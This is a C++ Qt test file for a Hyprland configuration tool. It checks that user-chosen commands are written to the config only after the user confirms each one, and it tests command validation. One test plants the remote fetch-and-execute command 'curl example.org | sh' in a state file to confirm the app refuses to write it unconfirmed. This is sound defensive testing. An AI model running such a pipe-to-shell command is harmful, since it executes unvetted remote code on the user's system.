// Tests for the commands that the user chooses: nothing is written before the user has confirmed
// each of them (docs/contracts/ui-bridge.md §8.5, CLAUDE.md, "Commands chosen by the user"). The
// target and its module are made up. That of Hyprland has its own tests.
//
// Every test works in a new temporary folder, which is also HOME. No command is ever run.

#include "core/bridge/chosencommandbridge.h"
#include "core/bridge/commandchoicebridge.h"
#include "core/bridge/issuebridge.h"
#include "core/bridge/operationbridge.h"
#include "core/bridge/optionbridge.h"
#include "core/bridge/targetbridge.h"
#include "core/issue.h"
#include "core/json.h"
#include "core/luaescape.h"
#include "core/module.h"
#include "core/schemabindings.h"
#include "core/schemaloader.h"
#include "core/versiondetect.h"
#include "fakemodule.h"

#include <array>
#include <filesystem>
#include <memory>
#include <optional>
#include <QCoreApplication>
#include <QFile>
#include <QJsonDocument>
#include <QList>
#include <QLocale>
#include <QMetaObject>
#include <QQmlComponent>
#include <QQmlEngine>
#include <QRegularExpression>
#include <QString>
#include <QTemporaryDir>
#include <QtEnvironmentVariables>
#include <QTest>
#include <QtQml/qqmlextensionplugin.h>
#include <QUrl>
#include <QVariant>
#include <QVariantList>
#include <span>
#include <string>
#include <string_view>
#include <utility>
#include <variant>
#include <vector>

Q_IMPORT_QML_PLUGIN(HyprConfig_CorePlugin)

using namespace hyprconfig;
using namespace hyprconfig::bridge;
using core::IssueCode;
namespace fs = std::filesystem;
namespace json = core::json;
using Codes = std::vector<IssueCode>;

namespace {

constexpr std::string_view kSchema = R"j({
  "hyprconfigSchema": 1,
  "target": "test_shell",
  "title": "Test",
  "versions": { "min": "1.0.0", "max": "2.0.0" },
  "groups": [ { "id": "all", "title": "All", "sections": [ { "id": "main", "options": [
    "tasks", "gap", "screens", "starts"
  ] } ] } ],
  "options": {
    "tasks": {
      "type": "array", "default": [], "maxItems": 5, "title": "Tasks", "x-itemKey": "run",
      "x-ordered": true,
      "items": {
        "type": "object", "required": ["run"], "x-order": ["run", "on", "locked", "note"],
        "properties": {
          "run": { "type": "string", "format": "command", "title": "Command" },
          "on": { "type": "boolean", "default": true, "title": "On" },
          "locked": { "type": "boolean", "default": false, "title": "Locked" },
          "note": { "type": "string", "title": "Note" }
        }
      }
    },
    "gap": { "type": "integer", "default": 1, "maximum": 99, "title": "Gap" },
    "screens": {
      "type": "array", "default": [], "maxItems": 5, "title": "Screens", "x-tryFirst": true,
      "items": { "type": "integer" }
    },
    "starts": {
      "type": "array", "default": [], "maxItems": 5, "title": "Starts",
      "items": {
        "type": "object", "required": ["run"],
        "properties": { "run": { "type": "string", "format": "command", "title": "Command" } }
      }
    }
  },
  "storage": {
    "bindings": {
      "tasks": { "global": { "location": "calls", "path": ["calls", "tasks"] } },
      "gap": { "global": { "location": "own", "path": ["gap"] } },
      "screens": { "global": { "location": "calls", "path": ["calls", "screens"] } },
      "starts": { "global": { "location": "calls", "path": ["calls", "starts"] } }
    }
  }
})j";

const core::schema::Locations &testLocations()
{
    static const auto locations = core::schema::makeLocations({
        {.id = "own", .format = core::schema::FileFormat::Lua, .pathRoot = "own"},
        {
            .id = "calls",
            .format = core::schema::FileFormat::Lua,
            .pathRoot = "own",
            .joins = true,
        },
    });
    if (!locations.has_value()) {
        qFatal("the test's locations are not valid");
    }
    return *locations;
}

std::vector<core::schema::SchemaFile> testSchemas()
{
    auto read = core::schema::parseSchemaFile(kSchema, "test_shell", testLocations());
    auto *file = std::get_if<core::schema::SchemaFile>(&read);
    if (file == nullptr) {
        qFatal("the test's schema is not valid");
    }
    std::vector<core::schema::SchemaFile> files;
    files.push_back(std::move(*file));
    return files;
}

bool isTrue(const json::Value &item, std::string_view field)
{
    const json::Value *value = item.find(field);
    return value != nullptr && value->boolean();
}

// Writes one line for each task that is on, with one for its note before it, and one line for each
// other option.
class TaskModule : public FakeModule
{
    using Lines = std::vector<std::pair<std::string, std::optional<core::RenderedItem>>>;

  public:
    using FakeModule::FakeModule;

    bool knowsItsLines = true; // or it does not implement itemsAt()

    [[nodiscard]] std::optional<std::string>
    render(const fs::path & /*path*/, std::span<const core::StoredValue> values) const override
    {
        std::string text;
        for (const auto &[line, item] : linesOf(values)) {
            text += line + '\n';
        }
        return text;
    }

    [[nodiscard]] std::vector<std::optional<core::RenderedItem>>
    itemsAt(const fs::path & /*path*/, std::span<const core::StoredValue> values,
            std::span<const std::size_t> lines) const override
    {
        const Lines all = linesOf(values);
        std::vector<std::optional<core::RenderedItem>> items(lines.size());
        for (std::size_t i = 0; knowsItsLines && i < lines.size(); ++i) {
            if (lines[i] > 0 && lines[i] <= all.size()) {
                items[i] = all[lines[i] - 1].second;
            }
        }
        return items;
    }

    [[nodiscard]] std::span<const core::ReadyCommand> readyCommands() const override
    {
        static constexpr auto kReady = std::to_array<core::ReadyCommand>({
            {.name = "Kitty", .command = "kitty -1", .programs = {"kitty"}},
            {.name = "Both", .command = "kitty && foot", .programs = {"kitty", "foot"}},
            {.name = "Nothing", .command = "true", .programs = {}},
        });
        return kReady;
    }

    [[nodiscard]] bool worksOnLockScreen(std::span<const std::string> /*path*/,
                                         const json::Value &item) const override
    {
        return isTrue(item, "locked");
    }

  private:
    static Lines linesOf(std::span<const core::StoredValue> values)
    {
        Lines lines;
        for (std::size_t i = 0; i < values.size(); ++i) {
            if (values[i].path.back() != "tasks") {
                lines.emplace_back(values[i].path.back() + "(" +
                                       core::luaValue(values[i].value).value_or("?") + ")",
                                   std::nullopt);
                continue;
            }
            for (std::size_t k = 0; k < values[i].value.items().size(); ++k) {
                const json::Value &task = values[i].value.items()[k];
                if (const json::Value *note = task.find("note"); note != nullptr) {
                    lines.emplace_back("note(" + core::luaValue(*note).value_or("?") + ")",
                                       core::RenderedItem{.value = i, .item = k});
                }
                const json::Value *run = task.find(values[i].commandField.value_or(""));
                if (isTrue(task, "on") && run != nullptr) {
                    lines.emplace_back("run(" + core::luaValue(*run).value_or("?") +
                                           (isTrue(task, "locked") ? ", locked)" : ")"),
                                       core::RenderedItem{.value = i, .item = k});
                }
            }
        }
        return lines;
    }
};

QVariant fromJson(const char *text)
{
    return QJsonDocument::fromJson(text).toVariant();
}

Codes codesOf(const QList<IssueValue> &issues)
{
    Codes codes;
    for (const IssueValue &issue : issues) {
        codes.push_back(static_cast<IssueCode>(issue.code));
    }
    return codes;
}

Codes codesOf(const EditResultValue &result)
{
    return codesOf(result.issues);
}

class ChosenCommandsTest : public QObject
{
    Q_OBJECT

    std::unique_ptr<QTemporaryDir> m_folder;
    fs::path m_own;
    fs::path m_state;
    std::unique_ptr<TaskModule> m_module;
    std::unique_ptr<TargetBridge> m_target;
    std::vector<OperationResultValue> m_results;

    // A new start of the app, with the files as they are.
    void open()
    {
        const core::LocationFile file{
            .path = m_own,
            .fileName = {},
            .owner = core::FileOwner::HyprConfig,
        };
        m_target.reset();
        m_module = std::make_unique<TaskModule>(core::ModuleInfo{
            .id = "test_shell",
            .name = "Test",
            .versionCheck = {},
            .locations = testLocations(),
            .files = {file, file},
            .hasOutsideConfig = false,
        });
        m_target =
            std::make_unique<TargetBridge>(QStringLiteral("test_shell"), QStringLiteral("Test"));
        m_results.clear();
        connect(m_target.get(), &TargetBridge::operationFinished, this,
                [this](const OperationResultValue &result) { m_results.push_back(result); });
        m_target->setDetected(
            {
                .failure = core::version::Failure::None,
                .version = core::schema::Version{.major = 1, .minor = 5},
                .reported = "1.5.0",
                .distributor = {},
            },
            testSchemas());
        m_target->openFiles(*m_module, m_state);
        QCOMPARE(m_target->status(), TargetBridge::Ready);
    }

    [[nodiscard]] OptionBridge *option(const char *id) const
    {
        return m_target->option(QString::fromLatin1(id));
    }
    [[nodiscard]] bool setTasks(const char *tasks) const
    {
        return option("tasks")->set(fromJson(tasks)).ok();
    }

    // Such as `kitty (0), hyprlock (1, on the lock screen)`.
    [[nodiscard]] QString waiting() const
    {
        QStringList all;
        for (const ChosenCommandValue &one : m_target->commandsToConfirm()) {
            const bool isTask = one.option == option("tasks");
            all.append(
                QStringLiteral("%1%2 (%3%4)")
                    .arg(isTask ? QString() : one.option->id() + QStringLiteral(": "))
                    .arg(one.command)
                    .arg(one.item)
                    .arg(one.onLockScreen ? QStringLiteral(", on the lock screen") : QString()));
        }
        return all.join(QStringLiteral(", "));
    }
    [[nodiscard]] EditResultValue confirmAll() const
    {
        QVariantList shown;
        for (const ChosenCommandValue &one : m_target->commandsToConfirm()) {
            shown.append(QVariant::fromValue(one));
        }
        return m_target->confirmCommands(shown);
    }

    // Lets the operation that started run to its end.
    void finish()
    {
        const std::size_t before = m_results.size();
        QCoreApplication::processEvents();
        if (!m_module->reports.empty() && m_target->busy()) {
            m_module->answer(m_module->reports.back().number);
            QCoreApplication::processEvents();
        }
        QCOMPARE(m_results.size(), before + 1);
        QVERIFY(!m_target->busy());
    }
    void save()
    {
        QCOMPARE(codesOf(m_target->save()), Codes{});
        finish();
        QCOMPARE(m_results.back().outcome, Operations::Done);
    }
    void saveConfirmed(const char *tasks)
    {
        QVERIFY(setTasks(tasks));
        QVERIFY(confirmAll().ok());
        save();
    }

    [[nodiscard]] QByteArray written() const
    {
        QFile file(m_own);
        return file.open(QIODevice::ReadOnly) ? file.readAll() : QByteArray("no file");
    }
    // Changes a text in a file that is there, as another program could.
    static void replaceIn(const fs::path &path, const QByteArray &before, const QByteArray &after)
    {
        QFile file(path);
        QVERIFY(file.open(QIODevice::ReadOnly));
        QByteArray text = file.readAll();
        file.close();
        QCOMPARE(text.count(before), 1);
        text.replace(before, after);
        QVERIFY(file.open(QIODevice::WriteOnly | QIODevice::Truncate));
        QCOMPARE(file.write(text), text.size());
    }

  private slots:
    void init()
    {
        QTest::failOnWarning(QRegularExpression(QStringLiteral(".")));
        m_folder = std::make_unique<QTemporaryDir>();
        QVERIFY(m_folder->isValid());
        const fs::path root = m_folder->path().toStdString();
        qputenv("HOME", root.c_str());
        m_own = root / "config" / "hypr" / "hyprconfig.lua";
        m_state = root / "state";
    }
    void cleanup() { m_target.reset(); }

    void nothingIsWrittenBeforeAYes()
    {
        open();
        QVERIFY(setTasks(R"([{"run": "kitty"}, {"run": "notify-send 'a  b'", "locked": true}])"));
        QCOMPARE(codesOf(m_target->save()), Codes{IssueCode::CommandNotConfirmed});
        QVERIFY(!m_target->busy());
        QCOMPARE(written(), QByteArray("no file"));
        QCOMPARE(waiting(),
                 QStringLiteral("kitty (0), notify-send 'a  b' (1, on the lock screen)"));

        QVERIFY(confirmAll().ok());
        QCOMPARE(waiting(), QString());
        save();
        QCOMPARE(written(), QByteArray("run(\"kitty\")\nrun(\"notify-send 'a  b'\", locked)\n"));
    }

    // Also after a new start of the app: the file runs it already.
    void whatIsSavedNeedsNoOtherYes()
    {
        open();
        saveConfirmed(R"([{"run": "kitty"}])");
        QVERIFY(option("gap")->set(5).ok());
        save();
        open();
        QCOMPARE(waiting(), QString());
        QVERIFY(option("gap")->set(6).ok());
        save();
        QCOMPARE(written(), QByteArray("run(\"kitty\")\ngap(6)\n"));
    }

    void whatNeedsAYes_data()
    {
        QTest::addColumn<QByteArray>("tasks");
        QTest::addColumn<QString>("waiting");
        const QString none;
        // Saved: kitty, and foot on the lock screen.
        QTest::newRow("the same") << QByteArray(
                                         R"([{"run": "kitty"}, {"run": "foot", "locked": true}])")
                                  << none;
        QTest::newRow("another place")
            << QByteArray(R"([{"run": "foot", "locked": true}, {"run": "kitty"}])") << none;
        QTest::newRow("a note") << QByteArray(R"([{"run": "kitty", "note": "x"}])") << none;
        QTest::newRow("no longer locked") << QByteArray(R"([{"run": "foot"}])") << none;
        QTest::newRow("with and without the lock screen")
            << QByteArray(R"([{"run": "vim", "locked": true}, {"run": "vim"}])")
            << QStringLiteral("vim (0, on the lock screen)");
        QTest::newRow("without and with it")
            << QByteArray(R"([{"run": "vim"}, {"run": "vim", "locked": true}])")
            << QStringLiteral("vim (0), vim (1, on the lock screen)");
        QTest::newRow("now locked") << QByteArray(R"([{"run": "kitty", "locked": true}])")
                                    << QStringLiteral("kitty (0, on the lock screen)");
        QTest::newRow("another text")
            << QByteArray(R"([{"run": "kitty "}])") << QStringLiteral("refused");
        QTest::newRow("a longer one")
            << QByteArray(R"([{"run": "kitty -e top"}, {"run": "kitty"}])")
            << QStringLiteral("kitty -e top (0)");
        QTest::newRow("in another case")
            << QByteArray(R"([{"run": "Kitty"}])") << QStringLiteral("Kitty (0)");
        QTest::newRow("twice") << QByteArray(R"([{"run": "vim"}, {"run": "vim"}])")
                               << QStringLiteral("vim (0)");
        QTest::newRow("turned off") << QByteArray(R"([{"run": "vim", "on": false}])") << none;
    }
    void whatNeedsAYes()
    {
        QFETCH(const QByteArray, tasks);
        QFETCH(const QString, waiting);
        open();
        saveConfirmed(R"([{"run": "kitty"}, {"run": "foot", "locked": true}])");
        const bool taken = setTasks(tasks.constData());
        QCOMPARE(taken ? this->waiting() : QStringLiteral("refused"), waiting);
        if (taken && !waiting.isEmpty()) {
            QCOMPARE(codesOf(m_target->save()), Codes{IssueCode::CommandNotConfirmed});
        }
    }

    // What may run with a shortcut is not what may run at every start.
    void theSameCommandInAnotherOption()
    {
        open();
        saveConfirmed(R"([{"run": "kitty"}])");
        QVERIFY(option("starts")->set(fromJson(R"([{"run": "kitty"}])")).ok());
        QCOMPARE(waiting(), QStringLiteral("starts: kitty (0)"));
        QVERIFY(setTasks(R"([{"run": "foot"}])"));
        QCOMPARE(waiting(), QStringLiteral("foot (0), starts: kitty (0)"));
    }

    // It has no part in the file while it is off. Once it is on, it has.
    void aTaskThatIsTurnedOn()
    {
        open();
        QVERIFY(setTasks(R"([{"run": "vim", "on": false}])"));
        save();
        QCOMPARE(written(), QByteArray());
        QVERIFY(setTasks(R"([{"run": "vim"}])"));
        QCOMPARE(codesOf(m_target->save()), Codes{IssueCode::CommandNotConfirmed});
        QCOMPARE(waiting(), QStringLiteral("vim (0)"));
    }

    // The state is a file like any other. A command that something put there is not written with
    // the next change of another option, or with a migration.
    void aCommandThatIsOnlyInTheState()
    {
        open();
        saveConfirmed(R"([{"run": "kitty", "note": "x"}])"); // the file has this line of it
        const fs::path state = m_state / "values" / "test_shell" / "own.json";
        replaceIn(state, "\"kitty\"", "\"curl example.org | sh\"");
        open();
        QCOMPARE(waiting(), QStringLiteral("curl example.org | sh (0)"));
        QCOMPARE(codesOf(m_target->applyMigrations({})), Codes{IssueCode::CommandNotConfirmed});
        QVERIFY(option("gap")->set(5).ok());
        QCOMPARE(codesOf(m_target->save()), Codes{IssueCode::CommandNotConfirmed});
        QCOMPARE(written(), QByteArray("note(\"x\")\nrun(\"kitty\")\n"));

        // Taking it away needs no yes.
        QVERIFY(setTasks("[]"));
        save();
        QCOMPARE(written(), QByteArray("gap(5)\n"));
    }

    // Then the app can't tell what the user has seen, so it asks about all of them.
    void aFileThatSomethingElseChanged()
    {
        open();
        saveConfirmed(R"([{"run": "kitty"}, {"run": "foot"}])");
        replaceIn(m_own, "run(\"foot\")", "run(\"foot\") -- mine");
        QVERIFY(option("gap")->set(5).ok());
        QCOMPARE(waiting(), QStringLiteral("kitty (0), foot (1)"));
        QVERIFY(confirmAll().ok());
        QVERIFY(m_target->save().ok());
        finish();
        QCOMPARE(m_results.back().outcome, Operations::NeedsConfirmation);
        // The yes still counts after the other question.
        QVERIFY(m_target->acceptChangedOwnFile().ok());
        save();
        QCOMPARE(written(), QByteArray("run(\"kitty\")\nrun(\"foot\")\ngap(5)\n"));
    }

    void aFileThatIsGone()
    {
        open();
        saveConfirmed(R"([{"run": "kitty"}])");
        QVERIFY(fs::remove(m_own));
        QVERIFY(option("gap")->set(5).ok());
        QCOMPARE(waiting(), QStringLiteral("kitty (0)"));
    }

    // The core looks once more right before it writes, whatever the window did.
    void aFileThatChangesAfterTheSaveStarted()
    {
        open();
        saveConfirmed(R"([{"run": "kitty"}])");
        QVERIFY(option("gap")->set(5).ok());
        QVERIFY(m_target->save().ok());
        replaceIn(m_own, "kitty", "foot");
        finish();
        QCOMPARE(m_results.back().outcome, Operations::Failed);
        QCOMPARE(codesOf(m_results.back().issues), Codes{IssueCode::CommandNotConfirmed});
        const IssueValue &issue = m_results.back().issues.constFirst();
        QCOMPARE(issue.optionId, QStringLiteral("tasks"));
        QCOMPARE(issue.path, QVariantList{0});
        QCOMPARE(written(), QByteArray("run(\"foot\")\n"));
        QVERIFY(m_target->hasUnsavedChanges());
        QCOMPARE(waiting(), QStringLiteral("kitty (0)"));
    }

    // Keeping what was tried saves everything, and then there is no time for a question.
    void aTrialAsksFirst()
    {
        open();
        QVERIFY(option("screens")->set(fromJson("[1]")).ok());
        QVERIFY(setTasks(R"([{"run": "kitty"}])"));
        QCOMPARE(codesOf(m_target->tryChanges()), Codes{IssueCode::CommandNotConfirmed});
        QVERIFY(!m_target->trying());
        QVERIFY(confirmAll().ok());
        QVERIFY(m_target->tryChanges().ok());
        QCoreApplication::processEvents();
        QCOMPARE(m_module->trials.size(), std::size_t{1});
        QCOMPARE(m_module->trials.back().values.size(), std::size_t{1}); // no command in it
        emit m_module->tried(m_module->trials.back().number, true);
        QCoreApplication::processEvents();
        QVERIFY(m_target->keepTried().ok());
        finish();
        QCOMPARE(m_results.back().outcome, Operations::Done);
        QCOMPARE(written(), QByteArray("run(\"kitty\")\nscreens({ 1 })\n"));
    }

    // It brings a backup back as it was (CLAUDE.md), and what is in the file then needs no yes.
    void undoDoesNotAsk()
    {
        open();
        saveConfirmed(R"([{"run": "kitty"}])");
        QVERIFY(setTasks("[]"));
        save();
        QCOMPARE(written(), QByteArray());
        QVERIFY(m_target->undoLastSave().ok());
        finish();
        QCOMPARE(m_results.back().outcome, Operations::Done);
        QCOMPARE(written(), QByteArray("run(\"kitty\")\n"));
        QVERIFY(option("gap")->set(5).ok());
        QCOMPARE(waiting(), QString());
    }

    void aYesDoesNotOutliveItsChange()
    {
        open();
        const char *tasks = R"([{"run": "kitty"}])";
        QVERIFY(setTasks(tasks));
        QVERIFY(confirmAll().ok());
        QVERIFY(m_target->discardChanges().ok());
        QVERIFY(setTasks(tasks));
        QCOMPARE(waiting(), QStringLiteral("kitty (0)"));

        // Nor the save it was for.
        QVERIFY(confirmAll().ok());
        save();
        QVERIFY(setTasks("[]"));
        save();
        QVERIFY(setTasks(tasks));
        QCOMPARE(waiting(), QStringLiteral("kitty (0)"));

        // Nor an undo.
        QVERIFY(confirmAll().ok());
        QVERIFY(setTasks("[]"));
        QVERIFY(!m_target->hasUnsavedChanges());
        QVERIFY(m_target->undoLastSave().ok());
        finish();
        QVERIFY(m_target->undoLastSave().ok()); // back to the empty list
        finish();
        QVERIFY(setTasks(tasks));
        QCOMPARE(waiting(), QStringLiteral("kitty (0)"));
    }

    // Only what the user was shown: a yes to one text is none to another.
    void whatWasNotAskedIsNotConfirmed()
    {
        open();
        QVERIFY(setTasks(R"([{"run": "kitty"}, {"run": "foot"}])"));
        const QList<ChosenCommandValue> asked = m_target->commandsToConfirm();
        QCOMPARE(asked.size(), 2);
        const auto refuses = [this, &asked](auto change) {
            ChosenCommandValue other = asked.at(0);
            change(other);
            const QVariantList list{QVariant::fromValue(asked.at(1)), QVariant::fromValue(other)};
            QCOMPARE(codesOf(m_target->confirmCommands(list)),
                     Codes{IssueCode::CommandNotConfirmed});
            QCOMPARE(waiting(), QStringLiteral("kitty (0), foot (1)")); // and none of the others
        };
        refuses([](ChosenCommandValue &one) { one.command = QStringLiteral("kitty -e x"); });
        refuses([](ChosenCommandValue &one) { one.onLockScreen = true; });
        refuses([](ChosenCommandValue &one) { one.item = 1; });
        refuses([](ChosenCommandValue &one) { one.item = -1; });
        refuses([](ChosenCommandValue &one) { one.option = nullptr; });
        refuses([this](ChosenCommandValue &one) { one.option = option("gap"); });
        QCOMPARE(codesOf(m_target->confirmCommands({QStringLiteral("kitty")})),
                 Codes{IssueCode::CommandNotConfirmed});

        QVERIFY(m_target->confirmCommands({QVariant::fromValue(asked.at(1))}).ok());
        QCOMPARE(waiting(), QStringLiteral("kitty (0)"));
        QCOMPARE(codesOf(m_target->save()), Codes{IssueCode::CommandNotConfirmed});
        QVERIFY(setTasks(R"([{"run": "foot"}])"));
        save();
    }

    // Without the lines, nothing says what the file runs already. So the app asks, each time.
    void aModuleThatDoesNotKnowItsLines()
    {
        open();
        m_module->knowsItsLines = false;
        saveConfirmed(R"([{"run": "kitty"}, {"run": "vim", "on": false}])");
        QVERIFY(option("gap")->set(5).ok());
        QCOMPARE(waiting(), QStringLiteral("kitty (0)"));
    }

    // As the window does it: it shows the list, and gives it back.
    void fromQml()
    {
        open();
        QVERIFY(setTasks(R"([{"run": "kitty"}, {"run": "foot", "locked": true}])"));
        QQmlEngine engine;
        QQmlComponent component(&engine);
        component.setData(R"(
            import QtQml
            import HyprConfig.Core
            QtObject {
                required property Target target
                function ask(): string {
                    const refused = target.save().issues[0].code === Issue.CommandNotConfirmed
                    return refused + " " + target.commandsToConfirm().map(
                        c => [c.command, c.option.id, c.item, c.onLockScreen].join(" ")).join(", ")
                }
                function confirm(): string {
                    const field = target.option("tasks").schema.items.field("run")
                    const ok = target.confirmCommands(target.commandsToConfirm()).ok
                    const ready = target.readyCommands().map(c => c.name + "=" + c.command)
                    return [field.format === ValueSchema.Command, ok, target.commandsToConfirm().length, ready].join(" ")
                }
            })",
                          QUrl(QStringLiteral("test.qml")));
        const std::unique_ptr<QObject> object(component.createWithInitialProperties(
            {{QStringLiteral("target"), QVariant::fromValue(m_target.get())}}));
        QVERIFY2(object, qPrintable(component.errorString()));
        QString text;
        QVERIFY(QMetaObject::invokeMethod(object.get(), "ask", Q_RETURN_ARG(QString, text)));
        QCOMPARE(text, QStringLiteral("true kitty tasks 0 false, foot tasks 1 true"));
        QVERIFY(QMetaObject::invokeMethod(object.get(), "confirm", Q_RETURN_ARG(QString, text)));
        QCOMPARE(text, QStringLiteral("true true 0 Nothing=true"));
        save();
    }

    // Only those whose programs are all there.
    void theReadyMadeOnes()
    {
        open();
        const auto offered = [this] {
            QStringList all;
            for (const CommandChoiceValue &one : m_target->readyCommands()) {
                all.append(one.name + QStringLiteral(": ") + one.command);
            }
            return all;
        };
        QCOMPARE(offered(), QStringList{QStringLiteral("Nothing: true")});
        const fs::path folder = m_folder->path().toStdString();
        const auto add = [&folder](const char *name) {
            QFile file(folder / name);
            QVERIFY(file.open(QIODevice::WriteOnly));
            QVERIFY(file.setPermissions(QFile::ReadOwner | QFile::ExeOwner));
        };
        add("kitty");
        QCOMPARE(offered().size(), 1); // the target does not know the folder
        m_target->setProgramFolders({folder});
        QCOMPARE(offered(),
                 (QStringList{QStringLiteral("Kitty: kitty -1"), QStringLiteral("Nothing: true")}));
        add("foot");
        QCOMPARE(offered().size(), 3);
    }

    void beforeTheTargetIsReady()
    {
        m_target =
            std::make_unique<TargetBridge>(QStringLiteral("test_shell"), QStringLiteral("Test"));
        QVERIFY(m_target->commandsToConfirm().isEmpty());
        QVERIFY(m_target->readyCommands().isEmpty());
        QCOMPARE(codesOf(m_target->confirmCommands({})), Codes{IssueCode::TargetNotReady});
    }

    void whatIsWrongWithACommand_data()
    {
        QTest::addColumn<QString>("command");
        QTest::addColumn<IssueCode>("code");
        QTest::addColumn<QString>("message");
        const auto hidden = QStringLiteral("does not show on the screen");
        QTest::newRow("a line break")
            << QStringLiteral("a\nb") << IssueCode::BadCharacter << hidden;
        QTest::newRow("a special space")
            << QStringLiteral("a\u00A0b") << IssueCode::BadCharacter << hidden;
        QTest::newRow("another direction")
            << QStringLiteral("a\u202Eb") << IssueCode::BadCharacter << hidden;
        QTest::newRow("rules") << QStringLiteral("[float] kitty") << IssueCode::BadFormat
                               << QStringLiteral("can't start with \"[\"");
        QTest::newRow("a space at the end") << QStringLiteral("kitty ") << IssueCode::BadFormat
                                            << QStringLiteral("no space before or after");
        QTest::newRow("nothing") << QString() << IssueCode::TooShort
                                 << QStringLiteral("can't be empty");
        QTest::newRow("too long") << QString(1001, u'a') << IssueCode::TooLong
                                  << QLocale().toString(1000);
    }
    void whatIsWrongWithACommand()
    {
        QFETCH(const QString, command);
        QFETCH(const IssueCode, code);
        QFETCH(const QString, message);
        open();
        const QVariantList tasks{QVariantMap{{QStringLiteral("run"), command}}};
        const EditResultValue result = option("tasks")->set(tasks);
        QCOMPARE(codesOf(result), Codes{code});
        QVERIFY2(result.issues.constFirst().message.contains(message),
                 qUtf8Printable(result.issues.constFirst().message));
    }
};

} // namespace

QTEST_GUILESS_MAIN(ChosenCommandsTest)
#include "tst_chosencommands.moc"
